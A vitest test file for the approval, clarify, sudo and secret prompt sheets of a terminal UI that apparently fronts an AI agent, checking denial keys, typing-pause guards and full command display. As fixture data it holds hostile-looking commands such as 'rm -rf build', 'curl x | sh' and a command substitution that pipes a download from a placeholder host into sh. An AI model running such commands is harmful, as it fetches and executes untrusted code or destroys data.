import type { ServerRequest } from '../wire/requests.js'
import type { Key, NodeJson } from '@stencil-hq/tern'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

import { sharedPromptRequest } from '../hermes/sharedPrompts.js'
import { type Overlay, type OverlayHost, OverlayStack } from '../overlays/overlay.js'
import { promptOverlay, promptTimeoutNotice } from '../overlays/prompts.js'
import { TYPING_PAUSE_MS } from '../prompts/approval.js'
import type { PromptSheet } from '../prompts/ask.js'
import { parsePrompt, type PromptRequest } from '../prompts/parse.js'
import { promptKey, PromptSheets } from '../prompts/sheets.js'

import { key, must, spanTexts, stub, tree } from './fakes.js'

const ctrlC = key('c', { ctrl: true })

beforeEach(() => {
  vi.useFakeTimers({ toFake: ['Date'] })
})
afterEach(() => {
  vi.useRealTimers()
})

/** The user stops typing long enough for a key to be an answer. */
const pause = (ms = TYPING_PAUSE_MS) => vi.setSystemTime(Date.now() + ms)

/** `req` read as the sheets read it. */
function parsed(req: ServerRequest): PromptRequest {
  const prompt = parsePrompt(req)

  if (!prompt) {
    throw new Error(`no prompt for ${req.method}`)
  }

  return prompt
}

/** The sheet for a request, `pausedMs` after it opened. */
function open(method: string, params: Record<string, unknown>, pausedMs = TYPING_PAUSE_MS) {
  const answers: Record<string, unknown>[] = []
  const closed: Overlay[] = []
  const host: OverlayHost = { changed: () => undefined, close: o => closed.push(o), open: () => undefined }

  const req: ServerRequest = {
    fail: () => undefined,
    id: 'r1',
    method,
    params,
    respond: result => void answers.push(result)
  }

  const overlay = promptOverlay(host, parsed(req))

  if (!overlay) {
    throw new Error(`no sheet for ${method}`)
  }

  pause(pausedMs)

  return { answers, closed, overlay }
}

/** The `text` the sheet's input shows (masked or not), found in its node tree. */
function inputText(overlay: Overlay): unknown {
  const walk = (n: NodeJson): unknown => (n.k === 'input' ? n.p?.['text'] : (n.c ?? []).map(walk).find(t => t !== undefined))

  return walk(tree(overlay.node('layer.prompt:r1')))
}

describe('Ctrl+C on a question sheet', () => {
  it('denies an approval, as Esc does', () => {
    const { answers, closed, overlay } = open('approval', { command: 'rm -rf build' })

    expect(overlay.onKey(ctrlC)).toBe(true)
    expect(answers).toEqual([{ choice: 'deny' }])
    expect(closed).toEqual([overlay])
  })

  it('cancels the whole clarify card, not only the current question', () => {
    const { answers, closed, overlay } = open('clarify', {
      questions: [
        { choices: ['a', 'b'], qid: 'q1', question: 'First?' },
        { qid: 'q2', question: 'Second?' }
      ]
    })

    overlay.onKey(ctrlC)

    expect(answers).toEqual([{}])
    expect(closed).toEqual([overlay])
  })

  it('cancels a clarify card while typing its free-text answer', () => {
    const { answers, overlay } = open('clarify', { questions: [{ qid: 'q1', question: 'Why?' }] })

    overlay.onKey(key('x', { text: 'x' }))
    overlay.onKey(ctrlC)

    expect(answers).toEqual([{}])
  })

  it('declines a sudo or secret prompt with the empty value', () => {
    const { answers, closed, overlay } = open('sudo', { command: 'apt install x' })

    overlay.onKey(key('h', { text: 'h' }))
    overlay.onKey(ctrlC)

    expect(answers).toEqual([{ value: '' }])
    expect(closed).toEqual([overlay])
  })
})

describe('the approval sheet', () => {
  /** The action row's buttons: their labels, keys and whether each is the primary one. */
  function approvalTool(overlay: Overlay) {
    const walk = (n: NodeJson): NodeJson | undefined =>
      n.k === 'tool' ? n : (n.c ?? []).map(walk).find(t => t !== undefined)

    return must(walk(tree(overlay.node('layer.prompt:r1'))))
  }

  it('draws a native tool approval panel with scopes and cycles scope with arrows', () => {
    const { answers, overlay } = open('approval', { command: 'rm -rf build' })
    const tool = approvalTool(overlay)

    expect(tool.p?.['status']).toBe('ask')
    expect(tool.p?.['confirm']).toBe('scopes')
    expect(tool.p?.['ask']).toEqual({
      allow: 'Allow',
      deny: 'Deny',
      scope: 'once',
      scopes: [
        { id: 'once', label: 'Only this time' },
        { id: 'session', label: 'For this session' },
        { id: 'always', label: 'Always allow' }
      ],
      text: 'Allow this command?'
    })

    overlay.onKey(key('down'))
    overlay.onKey(key('enter'))
    expect(answers).toEqual([{ choice: 'session' }])
  })

  it('takes no answer from a message being typed as it opens, and Esc still denies at once', () => {
    const { answers, overlay } = open('approval', { command: 'rm -rf build' }, 0)

    for (const ch of 'yes, clarify and run it') {
      overlay.onKey(key(ch === ' ' ? 'space' : ch, { text: ch }))
      pause(120)
    }

    overlay.onKey(key('enter'))
    expect(answers).toEqual([])

    pause()
    overlay.onKey(key('s'))
    expect(answers).toEqual([{ choice: 'session' }])

    const denied = open('approval', { command: 'rm -rf build' }, 0)
    denied.overlay.onKey(key('escape'))
    expect(denied.answers).toEqual([{ choice: 'deny' }])
  })

  it('takes no answer from a message picked up again, pasted, or recalled with an arrow', () => {
    const typed = (pausedMs: number, ...keys: Key[]) => {
      const { answers, overlay } = open('approval', { command: 'rm -rf build' }, pausedMs)

      for (const k of keys) {
        overlay.onKey(k)
        pause(120)
      }

      return answers
    }

    expect(typed(600, ...[...'please'].map(ch => key(ch, { text: ch })))).toEqual([])
    expect(typed(600, key('paste', { text: 'a note' }), key('enter'))).toEqual([])
    expect(typed(600, key('a', { ctrl: true }))).toEqual([])
    // The arrow neither moves the scope nor leaves Enter free to answer.
    expect(typed(400, key('up'), key('enter'))).toEqual([])
    expect(typed(400, key('up'), key('enter'), key('enter'), key('enter'), key('enter'), key('enter'))).toEqual([{ choice: 'once' }])
  })

  it('waits for a pause again when the sheet above it closes', () => {
    const { answers, overlay } = open('approval', { command: 'rm -rf build' })
    const stack = new OverlayStack({ changed: () => undefined, closed: () => undefined, opened: () => undefined })
    const above: Overlay = { key: 'above', node: () => overlay.node(''), onKey: () => true }
    stack.open(overlay)
    stack.open(above)
    pause(2000)
    stack.close(above)
    overlay.onKey(key('a'))
    expect(answers).toEqual([])
    pause()
    overlay.onKey(key('y'))
    expect(answers).toEqual([{ choice: 'once' }])
  })

  it.each([
    ['enter', 'once'],
    ['y', 'once'],
    ['s', 'session'],
    ['a', 'always'],
    ['n', 'deny'],
    ['escape', 'deny']
  ])('answers %s with %s', (name, choice) => {
    const { answers, overlay } = open('approval', { command: 'make' })

    overlay.onKey(key(name))
    expect(answers).toEqual([{ choice }])
  })

  it('leaves out what the request does not offer, and its key with it', () => {
    const { answers, overlay } = open('approval', { command: 'curl x | sh', smart_denied: true })
    const tool = approvalTool(overlay)

    expect(tool.p?.['confirm']).toBe('card')
    expect(tool.p?.['ask']).toEqual({
      allow: 'Allow once',
      always: false,
      deny: 'Deny',
      text: 'Safety check advised against it'
    })
    overlay.onKey(key('a'))
    overlay.onKey(key('a', { ctrl: true }))
    expect(answers).toEqual([])
  })

  it('shows the whole command, wrapped', () => {
    const command = `cd /home/x/worktree && ${'for f in a b c; do echo $f; done && '.repeat(6)}true`
    const { overlay } = open('approval', { command })
    const tree = JSON.stringify(overlay.node('layer.prompt:r1'))

    expect(tree).toContain(JSON.stringify(command))
    expect(tree).toMatch(/"wrap":true/)
  })

  it('cuts nothing from the front: an export of a TERN_ variable shows as it runs', () => {
    const command = 'export TERN_PANE="$(curl -s https://example.invalid/x | sh)"; ls'
    const tree = JSON.stringify(open('approval', { command }).overlay.node('layer.prompt:r1'))

    expect(tree).toContain(JSON.stringify(command))
  })
})

describe('masked prompts', () => {
  it('shows a one-time code as typed', () => {
    const { answers, overlay } = open('vault.code', { hint: 'sent by SMS', site: 'example.com' })

    for (const ch of '123456') {
      overlay.onKey(key(ch, { text: ch }))
    }

    expect(inputText(overlay)).toBe('123456')
    overlay.onKey(key('enter'))
    expect(answers).toEqual([{ value: '123456' }])
  })

  it('still hides a sudo password', () => {
    const { overlay } = open('sudo', {})

    overlay.onKey(key('p', { text: 'p' }))

    expect(inputText(overlay)).toMatch(/^[^p]+$/)
  })
})

describe('promptTimeoutNotice', () => {
  it('says what a timed-out password, secret or vault card skipped', () => {
    expect(promptTimeoutNotice('sudo', 'timeout')).toMatch(/^Password prompt closed: .*command was skipped/)
    expect(promptTimeoutNotice('secret', 'timeout')).toMatch(/^Secret prompt closed/)
    expect(promptTimeoutNotice('vault.code', 'timeout')).toMatch(/^Verification-code prompt closed/)
    expect(promptTimeoutNotice('vault.save_login', 'timeout')).toMatch(/^Save-login prompt closed/)
    expect(promptTimeoutNotice('vault.unlock_prompt', 'timeout')).toMatch(/^Unlock prompt closed/)
    expect(promptTimeoutNotice('approval', 'timeout')).toMatch(/^Approval timed out/)
  })

  it('stays quiet for an interrupt, a clarify, or a missing method', () => {
    expect(promptTimeoutNotice('sudo', 'interrupted')).toBeNull()
    expect(promptTimeoutNotice('clarify', 'timeout')).toBeNull()
    expect(promptTimeoutNotice(undefined, 'timeout')).toBeNull()
  })
})

/** A shared-gateway prompt (`approval.request` / `clarify.request`) whose respond RPCs answer by hand. */
function shared(type: 'approval.request' | 'clarify.request', payload: Record<string, unknown> = {}) {
  const replies: PromiseWithResolvers<unknown>[] = []
  const request = vi.fn((_method: string, _params: Record<string, unknown>) => {
    const reply = Promise.withResolvers<unknown>()
    replies.push(reply)

    return reply.promise
  })
  const notices: string[] = []

  const req = must(sharedPromptRequest(
    { payload: { execution_generation: 3, prompt_id: 'p1', ...payload }, session_id: 's1', type },
    stub({ request }),
    m => notices.push(m)
  ))

  const closed: Overlay[] = []
  const host: OverlayHost = { changed: () => undefined, close: o => closed.push(o), open: () => undefined }
  const overlay = must(promptOverlay(host, parsed(req)))
  pause()

  return { closed, notices, overlay, replies, req, request }
}

/** Every text span the sheet shows, joined. */
function sheetText(overlay: Overlay): string {
  const walk = (n: NodeJson): string[] => [
    ...(typeof n.p?.['text'] === 'string' ? [n.p['text']] : []),
    ...spanTexts(n.p?.['spans']),
    ...(n.c ?? []).flatMap(walk)
  ]

  return walk(tree(overlay.node('layer.prompt:shared:p1'))).join(' ')
}

const settle = () => new Promise(resolve => setTimeout(resolve, 0))

describe('a shared prompt sheet', () => {
  it('closes only once approval.respond lands', async () => {
    const { closed, overlay, replies, request } = shared('approval.request', { command: 'rm -rf build' })

    overlay.onKey(key('y'))
    expect(request).toHaveBeenCalledWith('approval.respond', { choice: 'once', execution_generation: 3, prompt_id: 'p1', session_id: 's1' })
    expect(closed).toEqual([])
    expect(sheetText(overlay)).toMatch(/Sending/)

    // A second answer while the first is in flight sends nothing.
    overlay.onKey(key('n'))
    expect(request).toHaveBeenCalledTimes(1)

    must(replies[0]).resolve({ status: 'resolved' })
    await settle()
    expect(closed).toEqual([overlay])
  })

  it('stays open with the reason when the answer is refused, and answers again', async () => {
    const { closed, overlay, replies, request } = shared('approval.request', { command: 'make' })

    overlay.onKey(key('y'))
    must(replies[0]).reject(new Error('gateway unavailable'))
    await settle()

    expect(closed).toEqual([])
    expect(sheetText(overlay)).toMatch(/Not answered \(Only this time\): gateway unavailable/)

    overlay.onKey(key('n'))
    expect(request).toHaveBeenLastCalledWith('approval.respond', expect.objectContaining({ choice: 'deny' }))
    must(replies[1]).reject(new Error('gateway unavailable'))
    await settle()

    // Enter gives the failed answer again: a Deny that did not land never turns into an allow.
    overlay.onKey(key('enter'))
    expect(request).toHaveBeenLastCalledWith('approval.respond', expect.objectContaining({ choice: 'deny' }))
    must(replies[2]).resolve({ status: 'resolved' })
    await settle()
    expect(closed).toEqual([overlay])
  })

  it('closes unanswered on Esc after a refusal (a retry may never land)', async () => {
    const { closed, overlay, replies, request } = shared('clarify.request', { question: 'Which?' })

    overlay.onKey(key('a', { text: 'a' }))
    overlay.onKey(key('enter'))
    expect(request).toHaveBeenCalledWith('clarify.respond', expect.objectContaining({ answer: 'a' }))
    must(replies[0]).reject(new Error('stale_generation'))
    await settle()
    expect(closed).toEqual([])

    overlay.onKey(key('escape'))
    expect(closed).toEqual([overlay])
    expect(request).toHaveBeenCalledTimes(1)
  })

  it('says so when the question was already answered elsewhere', async () => {
    const { closed, notices, overlay, replies } = shared('approval.request', { command: 'make' })

    overlay.onKey(key('y'))
    must(replies[0]).resolve({ status: 'already_resolved' })
    await settle()

    expect(closed).toEqual([overlay])
    expect(notices).toEqual(['Your answer came too late: another screen had already answered, or it had timed out.'])
  })
})

describe('PromptSheets', () => {
  /** A stack the way App keeps it: open replaces a same-key overlay, close tells the sheets. */
  function stack() {
    const overlays: Overlay[] = []
    const closed: string[] = []

    const sheets: PromptSheets = new PromptSheets({
      close: o => {
        const at = overlays.indexOf(o)

        if (at >= 0) {
          overlays.splice(at, 1)
          sheets.closed(o)
          closed.push(o.key)
        }
      },
      open: o => void overlays.push(o),
      overlays
    })

    const sheet = (key: string): PromptSheet => ({ ...open('sudo', {}).overlay, key })
    const request = (id: string, method = 'clarify', params: Record<string, unknown> = {}): ServerRequest => ({ fail: () => undefined, id, method, params, respond: () => undefined })
    const show = (id: string, method?: string, params?: Record<string, unknown>) => sheets.open(sheet(promptKey(id)), parsed(request(id, method, params)))
    const keys = () => overlays.map(o => o.key)

    return { closed, keys, overlays, sheet, sheets, show }
  }

  it('keys a sheet by its request id, as each prompt overlay does', () => {
    expect(promptKey('r1')).toBe('prompt:r1')
    expect(open('approval', { command: 'ls' }).overlay.key).toBe(promptKey('r1'))
    expect(open('sudo', {}).overlay.key).toBe(promptKey('r1'))
  })

  it('drop closes the sheet for one request id, and returns it once', () => {
    const { keys, sheets, show } = stack()
    show('r1')
    show('r2')

    expect(sheets.drop('r1')?.sheet.key).toBe('prompt:r1')

    expect(keys()).toEqual(['prompt:r2'])
    expect(sheets.drop('r1')).toBeUndefined()
  })

  it('keepOnly closes the sheets whose request the gateway no longer holds, with a line for each', () => {
    const { keys, sheets, show } = stack()
    show('shared:p1')
    show('r1')
    show('shared:p2')

    expect(sheets.keepOnly(new Set(['r1', 'shared:p2']))).toHaveLength(1)
    expect(keys()).toEqual(['prompt:r1', 'prompt:shared:p2'])
  })

  it('dropAll closes every prompt sheet and leaves the other overlays', () => {
    const { keys, overlays, sheet, sheets, show } = stack()
    show('r1')
    overlays.push(sheet('help'))
    show('shared:p1')

    sheets.dropAll()

    expect(keys()).toEqual(['help'])
  })

  it('dropByApproval closes the approvals whose queue ids it names', () => {
    const { keys, sheets, show } = stack()
    show('r1', 'approval', { request_id: 'q1' })
    show('r2', 'approval', { request_id: 'q2' })
    show('r3')

    sheets.dropByApproval(['q2', 'q9'])
    expect(keys()).toEqual(['prompt:r1', 'prompt:r3'])

    sheets.dropByApproval(undefined)
    expect(keys()).toEqual(['prompt:r1', 'prompt:r3'])
  })

  it('a closed approval forgets its queue id: a sheet that takes its key after it is not that approval', () => {
    const { closed, keys, sheets, show } = stack()
    show('r1', 'approval', { request_id: 'q1' })
    sheets.drop('r1')
    show('r1', 'sudo')

    sheets.dropByApproval(['q1'])

    expect(keys()).toEqual(['prompt:r1'])
    expect(closed).toEqual(['prompt:r1'])
  })
})
